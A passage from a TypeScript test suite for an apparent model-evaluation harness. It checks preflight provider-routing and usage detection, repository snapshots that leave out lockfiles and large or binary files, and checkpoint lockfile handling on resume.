      maxUsd: 20.91, programId: "p2ro-pf-unmetered", budgetDbPath: pfUnmeteredDb, outputDir: pfUnmeteredOut,
      goCacheDir: SHARED_GOCACHE, env: validEnv(), transport: pfUnmeteredTransport,
    });
    expect(u1.ok).toBe(false);
    expect(u1.issues).toContain("PREFLIGHT_USAGE_UNMETERED:opus-5-5");
    const u2 = await runStage0Executor({
      corpusPath: pfUnmeteredFx.corpusPath, candidateDir: pfUnmeteredFx.candDir, expectedRevisionSha256: pfUnmeteredFx.revision_sha256,
      maxUsd: 20.91, programId: "p2ro-pf-unmetered", budgetDbPath: pfUnmeteredDb, outputDir: pfUnmeteredOut,
      resume: true, goCacheDir: SHARED_GOCACHE, env: validEnv(), transport: pfUnmeteredTransport,
    });
    expect(u2.ok).toBe(true);
    expect(u2.cells_completed).toBe(45);
    expect(u2.issues).toEqual([]);

    // 1b. UNPINNED_PROVIDER_ROUTED persists preflight_attempts and resumes cleanly on the SAME program_id, still capped at 3
    const pfUnpinnedFx = makeMiniStage0Suite();
    const pfUnpinnedDb = join(pfUnpinnedFx.root, "pf-unpinned.sqlite");
    const pfUnpinnedOut = join(pfUnpinnedFx.root, "pf-unpinned-out");
    const pfUnpinnedBase = makeStubTransport();
    let badRouteCount = 0;
    const pfUnpinnedTransport: ModelTransport = {
      async send(req) {
        if (req.phase === "preflight" && req.slot === "neon-zdr" && badRouteCount < 1) {
          badRouteCount++;
          return { text: "OK", usage: makeUsage(req), routed_provider: "UnpinnedProvider" };
        }
        return await pfUnpinnedBase.transport.send(req);
      },
    };
    const p1 = await runStage0Executor({
      corpusPath: pfUnpinnedFx.corpusPath, candidateDir: pfUnpinnedFx.candDir, expectedRevisionSha256: pfUnpinnedFx.revision_sha256,
      maxUsd: 20.91, programId: "p2ro-pf-unpinned", budgetDbPath: pfUnpinnedDb, outputDir: pfUnpinnedOut,
      goCacheDir: SHARED_GOCACHE, env: validEnv(), transport: pfUnpinnedTransport,
    });
    expect(p1.ok).toBe(false);
    expect(p1.issues).toContain("UNPINNED_PROVIDER_ROUTED:neon-zdr:UnpinnedProvider");
    const p2StopTransport: ModelTransport = {
      async send(req) {
        if (req.phase !== "preflight") throw new Error("PREFLIGHTS_VERIFIED_STOP");
        return await pfUnpinnedTransport.send(req);
      },
    };
    const p2 = await runStage0Executor({
      corpusPath: pfUnpinnedFx.corpusPath, candidateDir: pfUnpinnedFx.candDir, expectedRevisionSha256: pfUnpinnedFx.revision_sha256,
      maxUsd: 20.91, programId: "p2ro-pf-unpinned", budgetDbPath: pfUnpinnedDb, outputDir: pfUnpinnedOut,
      resume: true, goCacheDir: SHARED_GOCACHE, env: validEnv(), transport: p2StopTransport,
    });
    expect(p2.preflights_completed).toEqual([...SIMPLIFY_MODEL_SLOTS]);
    expect(p2.issues.some((i) => i.includes("PREFLIGHT_AMBIGUOUS_RETRY"))).toBe(false);

    const pfCapFx = makeMiniStage0Suite();
    const pfCapDb = join(pfCapFx.root, "pf-cap.sqlite");
    const pfCapOut = join(pfCapFx.root, "pf-cap-out");
    const alwaysUnpinned: ModelTransport = {
      async send(req) {
        if (req.phase === "preflight" && req.slot === "neon-zdr") return { text: "OK", usage: makeUsage(req), routed_provider: "BadProv" };
        return await pfUnpinnedBase.transport.send(req);
      },
    };
    for (let i = 0; i < 3; i++) {
      const r = await runStage0Executor({
        corpusPath: pfCapFx.corpusPath, candidateDir: pfCapFx.candDir, expectedRevisionSha256: pfCapFx.revision_sha256,
        maxUsd: 20.91, programId: "p2ro-pf-cap", budgetDbPath: pfCapDb, outputDir: pfCapOut,
        resume: i > 0, goCacheDir: SHARED_GOCACHE, env: validEnv(), transport: alwaysUnpinned,
      });
      expect(r.ok).toBe(false);
      expect(r.issues).toContain("UNPINNED_PROVIDER_ROUTED:neon-zdr:BadProv");
    }
    const pfMaxRes = await runStage0Executor({
      corpusPath: pfCapFx.corpusPath, candidateDir: pfCapFx.candDir, expectedRevisionSha256: pfCapFx.revision_sha256,
      maxUsd: 20.91, programId: "p2ro-pf-cap", budgetDbPath: pfCapDb, outputDir: pfCapOut,
      resume: true, goCacheDir: SHARED_GOCACHE, env: validEnv(), transport: alwaysUnpinned,
    });
    expect(pfMaxRes.ok).toBe(false);
    expect(pfMaxRes.issues).toContain("PREFLIGHT_MAX_ATTEMPTS:neon-zdr");

  }, 90_000);

  test("p2-ro Blocker 2: snapshotRepoFiles excludes lockfiles/binaries, marks omissions explicitly, and prevents paired-arm visibility confound", async () => {
    const snapFx = makeMiniStage0Suite();
    const tsRepo = snapFx.tsRepo;
    mkdirSync(join(tsRepo, "assets"), { recursive: true });
    writeFileSync(join(tsRepo, "bun.lock"), "LOCK_DATA\n".repeat(3000), "utf8");
    writeFileSync(join(tsRepo, "package-lock.json"), "{}\n".repeat(7000), "utf8");
    writeFileSync(join(tsRepo, "go.sum"), "example.com/x v1.0.0 h1:abc\n".repeat(600), "utf8");
    writeFileSync(join(tsRepo, "Cargo.lock"), "# lock\n".repeat(2000), "utf8");
    writeFileSync(join(tsRepo, "assets/a.bin"), Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x00, 0x01, 0x02, 0x03]));
    writeFileSync(join(tsRepo, "src/big.ts"), "export const pad = " + JSON.stringify("x".repeat(36_000)) + ";\n", "utf8");
    const addRes = spawnSync("git", ["add", "-A"], { cwd: tsRepo, encoding: "utf8" });
    expect(addRes.status).toBe(0);
    const cmRes = spawnSync("git", ["-c", "user.name=Eval Test", "-c", "user.email=eval@example.com", "commit", "-m", "add lockfiles binary and big file"], { cwd: tsRepo, encoding: "utf8" });
    expect(cmRes.status).toBe(0);
    const newSha = spawnSync("git", ["rev-parse", "HEAD"], { cwd: tsRepo, encoding: "utf8" }).stdout.trim();
    const corpusObj = JSON.parse(readFileSync(snapFx.corpusPath, "utf8")) as { tasks: Array<Record<string, unknown>> };
    corpusObj.tasks[0]!.base_commit_sha = newSha;
    const newCorpusText = JSON.stringify(corpusObj, null, 2) + "\n";
    writeFileSync(snapFx.corpusPath, newCorpusText, "utf8");
    writeFileSync(join(snapFx.corpusDir, "STAGE0_SHA256SUMS"), `${sha256Text(newCorpusText)}  stage0-corpus.json\n`, "utf8");
    let untouchedFuBody = "";
    let directFuBody = "";
    const snapTransport: ModelTransport = {
      async send(req) {
        const usage = makeUsage(req);
        const routed = req.slot === "neon-zdr" ? "Google Vertex" : req.slot === "particle-1" ? "Particle AI" : undefined;
        if (req.phase === "preflight") return { text: "OK", usage, ...(routed ? { routed_provider: routed } : {}) };
        if (req.taskId !== "syn-ts-real") throw new Error("STOP_AFTER_SNAP_CHECK");
        if (req.conditionId === "untouched-original" && req.phase === "followup") {
          untouchedFuBody = JSON.stringify(req.body);
          return { text: JSON.stringify({ action: "no_edit", edits: [] }), usage };
        }
        if (req.conditionId === "direct-prompt" && req.phase === "upfront") {
          return { text: JSON.stringify({ action: "edit", edits: [{ path: "src/big.ts", content: "export const pad = 1;\n" }] }), usage };
        }
        if (req.conditionId === "direct-prompt" && req.phase === "followup") {
          directFuBody = JSON.stringify(req.body);
          throw new Error("STOP_AFTER_SNAP_CHECK");
        }
        return { text: JSON.stringify({ action: "no_edit", edits: [] }), usage };
      },
    };
    await runStage0Executor({
      corpusPath: snapFx.corpusPath, candidateDir: snapFx.candDir, expectedRevisionSha256: snapFx.revision_sha256,
      maxUsd: 20.91, programId: "p2ro-snap", budgetDbPath: join(snapFx.root, "snap.sqlite"),
      goCacheDir: SHARED_GOCACHE, env: validEnv(), transport: snapTransport,
    });
    expect(untouchedFuBody).toContain("=== FILE: src/calc.ts ===");
    expect(untouchedFuBody).not.toContain("=== FILE: bun.lock ===");
    expect(untouchedFuBody).not.toContain("=== FILE: package-lock.json ===");
    expect(untouchedFuBody).not.toContain("=== FILE: go.sum ===");
    expect(untouchedFuBody).not.toContain("=== FILE: Cargo.lock ===");
    expect(untouchedFuBody).not.toContain("=== FILE: assets/a.bin ===");
    expect(untouchedFuBody).not.toContain("=== FILE: src/big.ts ===");
    expect(untouchedFuBody).toContain("=== SNAPSHOT_OMITTED");
    expect(untouchedFuBody).toContain("assets/a.bin (binary)");
    expect(untouchedFuBody).toContain("src/big.ts (file_too_large)");
    expect(directFuBody).toContain("=== FILE: src/calc.ts ===");
    expect(directFuBody).not.toContain("=== FILE: src/big.ts ===");
    expect(directFuBody).toContain("src/big.ts (omitted_at_base)");
    const budDir = makeTemp("simplify-s0-snap-budget-");
    writeFileSync(join(budDir, "pnpm-lock.yaml"), "k: v\n".repeat(500), "utf8");
    writeFileSync(join(budDir, "yarn.lock"), "k: v\n".repeat(500), "utf8");
    writeFileSync(join(budDir, "uv.lock"), "k = 1\n".repeat(500), "utf8");
    writeFileSync(join(budDir, "a.ts"), "export const a = 1;\n", "utf8");
    writeFileSync(join(budDir, "z.ts"), "export const z = " + JSON.stringify("y".repeat(400)) + ";\n", "utf8");
    const budSnap = snapshotRepoFiles(budDir, 200, 1000);
    expect(budSnap.truncated).toBe(true);
    expect(budSnap.text).toContain("=== FILE: a.ts ===");
    expect(budSnap.text).toContain("z.ts (budget_exceeded)");
    expect(budSnap.omitted.has("z.ts")).toBe(true);
    expect(budSnap.text).not.toContain("pnpm-lock.yaml");

  }, 60_000);

  test("p2-ro Blocker 3: concurrent --resume fails closed with CHECKPOINT_LOCKED without crashing a live lease, and stale PID locks recover", async () => {
    const lockFx = makeMiniStage0Suite();
    const lockDb = join(lockFx.root, "lock.sqlite");
    const lockOut = join(lockFx.root, "lock-out");
    const lockCp = join(lockOut, "stage0-checkpoint.json");
    const lockFile = lockCp + ".lock";
    const lockBase = makeStubTransport();
    let releaseGate!: () => void;
    let enteredCell!: () => void;
    const gatePromise = new Promise<void>((r) => { releaseGate = r; });
    const enteredPromise = new Promise<void>((r) => { enteredCell = r; });
    let pausedOnce = false;
    const pausingTransport: ModelTransport = {
      async send(req) {
        if (req.phase !== "preflight" && !pausedOnce) {
          pausedOnce = true;
          enteredCell();
          await gatePromise;
        }
        return await lockBase.transport.send(req);
      },
    };
    const liveRunP = runStage0Executor({
      corpusPath: lockFx.corpusPath, candidateDir: lockFx.candDir, expectedRevisionSha256: lockFx.revision_sha256,
      maxUsd: 20.91, programId: "p2ro-lock", budgetDbPath: lockDb, outputDir: lockOut,
      goCacheDir: SHARED_GOCACHE, env: validEnv(), transport: pausingTransport,
    });
    await enteredPromise;
    expect(existsSync(lockFile)).toBe(true);
    const concurrentRes = await runStage0Executor({
      corpusPath: lockFx.corpusPath, candidateDir: lockFx.candDir, expectedRevisionSha256: lockFx.revision_sha256,
      maxUsd: 20.91, programId: "p2ro-lock", budgetDbPath: lockDb, outputDir: lockOut,
      resume: true, goCacheDir: SHARED_GOCACHE, env: validEnv(), transport: lockBase.transport,
    });
    expect(concurrentRes.ok).toBe(false);
    expect(concurrentRes.issues).toContain("CHECKPOINT_LOCKED");
    // Live runner's open lease must still be open (not crashed!)
    const checkLedger = ProgramBudgetLedger.open(lockDb);
    try {
      const liveSt = checkLedger.getProgramBudgetStatus("p2ro-lock");
      expect(liveSt.open_leases.length).toBe(1);
    } finally { checkLedger.close(); }
    releaseGate();
    const liveRes = await liveRunP;
    expect(liveRes.ok).toBe(true);
    expect(liveRes.cells_completed).toBe(45);
    expect(existsSync(lockFile)).toBe(false);

    // 3b. Stale dead-PID lockfile auto-recovers on --resume; corrupt lockfile fails closed with CHECKPOINT_LOCKED
    const staleFx = makeMiniStage0Suite();
    const staleDb = join(staleFx.root, "stale.sqlite");
    const staleOut = join(staleFx.root, "stale-out");
    const staleLock = join(staleOut, "stage0-checkpoint.json.lock");
    const staleBase = makeStubTransport();
    let failFirstCell = true;
    const crashOnceTransport: ModelTransport = {
      async send(req) {
        if (req.phase !== "preflight" && failFirstCell) { failFirstCell = false; throw new Error("SIMULATED_CRASH"); }
        return await staleBase.transport.send(req);
      },
    };
    const cr = await runStage0Executor({
      corpusPath: staleFx.corpusPath, candidateDir: staleFx.candDir, expectedRevisionSha256: staleFx.revision_sha256,
      maxUsd: 20.91, programId: "p2ro-stale", budgetDbPath: staleDb, outputDir: staleOut,
      goCacheDir: SHARED_GOCACHE, env: validEnv(), transport: crashOnceTransport,
    });
    expect(cr.status).toBe("crashed");
    expect(existsSync(staleLock)).toBe(false);
    writeFileSync(staleLock, "corrupt-not-json", "utf8");
    const corruptRes = await runStage0Executor({
      corpusPath: staleFx.corpusPath, candidateDir: staleFx.candDir, expectedRevisionSha256: staleFx.revision_sha256,
      maxUsd: 20.91, programId: "p2ro-stale", budgetDbPath: staleDb, outputDir: staleOut,
      resume: true, goCacheDir: SHARED_GOCACHE, env: validEnv(), transport: staleBase.transport,
    });
    expect(corruptRes.ok).toBe(false);
    expect(corruptRes.issues).toContain("CHECKPOINT_LOCKED");
    expect(existsSync(staleLock)).toBe(true);
    writeFileSync(staleLock, JSON.stringify({ pid: 999_999_999, token: "dead-proc" }) + "\n", "utf8");
    let sawCellAfterStale = false;
    const staleVerifyTransport: ModelTransport = {
      async send(req) {
        if (req.phase !== "preflight") { sawCellAfterStale = true; throw new Error("STALE_RECOVERED_STOP"); }
        return await staleBase.transport.send(req);
      },
    };
    const recoveredRes = await runStage0Executor({
      corpusPath: staleFx.corpusPath, candidateDir: staleFx.candDir, expectedRevisionSha256: staleFx.revision_sha256,
      maxUsd: 20.91, programId: "p2ro-stale", budgetDbPath: staleDb, outputDir: staleOut,
      resume: true, goCacheDir: SHARED_GOCACHE, env: validEnv(), transport: staleVerifyTransport,
    });
    expect(sawCellAfterStale).toBe(true);
    expect(recoveredRes.issues.some((i) => i.includes("CHECKPOINT_LOCKED"))).toBe(false);
    expect(existsSync(staleLock)).toBe(false);
  }, 120_000);
});
